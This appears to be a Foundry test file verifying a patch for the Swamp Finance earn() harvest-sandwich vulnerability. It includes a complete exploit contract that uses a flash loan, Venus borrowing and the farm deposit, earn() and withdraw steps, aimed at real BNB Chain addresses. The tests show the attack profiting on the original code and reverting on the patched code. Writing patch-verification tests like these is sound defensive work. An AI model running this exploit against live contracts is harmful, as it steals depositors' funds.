// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Swamp Finance (Nov 2023) earn() harvest sandwich.
//
// The fix (patch/fix.diff): StrategyBelt_Token.earn() gets the contract's existing
// onlyAllowGov modifier, so only govAddress can harvest and compound (as in AutoFarm's
// StratX2, which this strategy forks). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/StrategyBelt_Token.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-11-SwampFinance_exp --match-path test/SwampFinance_patch.sol -vv

interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
}

interface IWBNBLike is IERC20Like {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
}

interface IBeltBNB is IERC20Like {
    function deposit(uint256 _amount, uint256 _minShares) external;
    function withdraw(uint256 _shares, uint256 _minAmount) external;
}

interface INativeFarmLike {
    function deposit(uint256 _pid, uint256 _wantAmt) external;
    function withdraw(uint256 _pid, uint256 _wantAmt) external;
}

interface IStrategyBelt {
    function earn() external;
    function govAddress() external view returns (address);
    function wantLockedTotal() external view returns (uint256);
    function sharesTotal() external view returns (uint256);
}

interface IVToken {
    function mint(uint256 mintAmount) external returns (uint256);
    function redeemUnderlying(uint256 redeemAmount) external returns (uint256);
}

interface IVBNB {
    function borrow(uint256 borrowAmount) external returns (uint256);
    function repayBorrow() external payable;
}

interface IComptrollerLike {
    function enterMarkets(address[] memory vTokens) external returns (uint256[] memory);
}

interface IDPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant BUSDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IBeltBNB constant BELTBNB = IBeltBNB(0xa8Bb71facdd46445644C277F9499Dd22f6F0A30C);
IDPP constant DPP = IDPP(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
IComptrollerLike constant VENUS = IComptrollerLike(0xfD36E2c2a6789Db23113685031d7F16329158384);
IVToken constant VUSDT = IVToken(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
IVBNB constant VBNB = IVBNB(0xA07c5b74C9B40447a954e1466938b865b6BBea36);
INativeFarmLike constant FARM = INativeFarmLike(0x33AdBf5f1ec364a4ea3a5CA8f310B597B8aFDee3);
IStrategyBelt constant STRAT = IStrategyBelt(0xdA937DDD1F2bd57F507f5764a4F9550c750F7B31);
uint256 constant PID = 135;

/// The DeFiHackLabs attack from test/SwampFinance_exp.sol (and the Playground's
/// synthetic exploit), moved into its own contract so it can run against both versions.
contract SwampAttacker {
    function run() external {
        DPP.flashLoan(3100e18, 150_000e18, address(this), bytes("_"));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256 quoteAmount, bytes calldata) external {
        BUSDT.approve(address(VUSDT), type(uint256).max);
        WBNB.approve(address(BELTBNB), type(uint256).max);
        BELTBNB.approve(address(FARM), type(uint256).max);
        BELTBNB.approve(address(BELTBNB), type(uint256).max);
        address[] memory vTokens = new address[](2);
        vTokens[0] = address(VUSDT);
        vTokens[1] = address(VBNB);
        VENUS.enterMarkets(vTokens);

        uint256 cachedBUSDTbalance = BUSDT.balanceOf(address(this));
        VUSDT.mint(cachedBUSDTbalance);
        VBNB.borrow(500 ether);
        WBNB.deposit{value: address(this).balance}();
        BELTBNB.deposit(WBNB.balanceOf(address(this)), 1);
        FARM.deposit(PID, BELTBNB.balanceOf(address(this)));
        STRAT.earn();
        FARM.withdraw(PID, type(uint256).max);
        BELTBNB.withdraw(BELTBNB.balanceOf(address(this)), 1);
        WBNB.withdraw(500 ether);
        VBNB.repayBorrow{value: 500 ether}();
        VUSDT.redeemUnderlying(cachedBUSDTbalance);

        WBNB.transfer(address(DPP), baseAmount);
        BUSDT.transfer(address(DPP), quoteAmount);
    }

    receive() external payable {}
}

contract SwampFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xda937ddd1f2bd57f507f5764a4f9550c750f7b31.hex";
    uint256 constant SEED_WBNB = 1e15;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 33_112_358);
        vm.label(address(STRAT), "StrategyBelt_Token");
        vm.label(address(FARM), "NativeFarm");
        vm.label(address(BELTBNB), "beltBNB");
    }

    function _applyPatch() internal {
        vm.etch(address(STRAT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (SwampAttacker attacker) {
        attacker = new SwampAttacker{salt: keccak256("swamp-patch")}();
        // The same seed balances as the original test's deal() calls.
        deal(address(WBNB), address(attacker), SEED_WBNB);
        deal(address(BUSDT), address(attacker), 155_049_710_721_328_089);
        deal(address(BELTBNB), address(attacker), 1_272_113_372_028_660);
    }

    /// Control: on the original code the deposit -> earn -> withdraw sandwich is profitable.
    function test_vulnerable_harvestSandwichProfits() public {
        SwampAttacker attacker = _newAttacker();
        uint256 wltBefore = STRAT.wantLockedTotal();
        attacker.run();
        uint256 bal = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB after", bal, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", bal - SEED_WBNB, 18);
        emit log_named_decimal_uint("vulnerable: wantLockedTotal before", wltBefore, 18);
        emit log_named_decimal_uint("vulnerable: wantLockedTotal after", STRAT.wantLockedTotal(), 18);
        assertGt(bal, SEED_WBNB + 0.5 ether, "attacker skims the harvest");
    }

    /// The patched strategy: the attacker's earn() reverts, the whole transaction unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SwampAttacker attacker = _newAttacker();
        uint256 wltBefore = STRAT.wantLockedTotal();
        uint256 sharesBefore = STRAT.sharesTotal();
        uint256 stratBeltBefore = BELTBNB.balanceOf(address(STRAT));

        vm.expectRevert(bytes("Not authorised"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WBNB after", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: wantLockedTotal", STRAT.wantLockedTotal(), 18);
        emit log_named_decimal_uint("patched: sharesTotal", STRAT.sharesTotal(), 18);
        assertEq(WBNB.balanceOf(address(attacker)), SEED_WBNB, "no profit: attacker keeps only its seed");
        assertEq(STRAT.wantLockedTotal(), wltBefore, "wantLockedTotal unchanged");
        assertEq(STRAT.sharesTotal(), sharesBefore, "sharesTotal unchanged");
        assertEq(BELTBNB.balanceOf(address(STRAT)), stratBeltBefore, "strategy holdings unchanged");
    }

    /// The patch keeps compounding working: governance can still call earn(), which credits the
    /// harvest to wantLockedTotal without minting shares (the yield goes to existing holders).
    function test_patched_govEarnStillCompounds() public {
        _applyPatch();
        address gov = STRAT.govAddress();
        uint256 wltBefore = STRAT.wantLockedTotal();
        uint256 sharesBefore = STRAT.sharesTotal();

        vm.prank(makeAddr("anyone"));
        vm.expectRevert(bytes("Not authorised"));
        STRAT.earn();

        vm.prank(gov);
        STRAT.earn();
        emit log_named_address("patched: govAddress", gov);
        emit log_named_decimal_uint("patched: harvest credited to wantLockedTotal", STRAT.wantLockedTotal() - wltBefore, 18);
        assertGt(STRAT.wantLockedTotal(), wltBefore, "harvest compounded");
        assertEq(STRAT.sharesTotal(), sharesBefore, "no shares minted by earn");
    }

    /// Honest users still deposit and withdraw through NativeFarm against the patched strategy.
    function test_patched_depositWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 100 ether;
        deal(address(BELTBNB), alice, amount);

        vm.startPrank(alice);
        BELTBNB.approve(address(FARM), amount);
        FARM.deposit(PID, amount);
        assertEq(BELTBNB.balanceOf(alice), 0, "deposited");
        assertGt(STRAT.sharesTotal(), 0);
        FARM.withdraw(PID, type(uint256).max);
        vm.stopPrank();

        uint256 back = BELTBNB.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice beltBNB back", back, 18);
        assertGt(back, (amount * 995) / 1000, "withdrawal returns the deposit (minus at most the capped fees)");
        assertLe(back, amount, "no free yield without a harvest");
    }
}
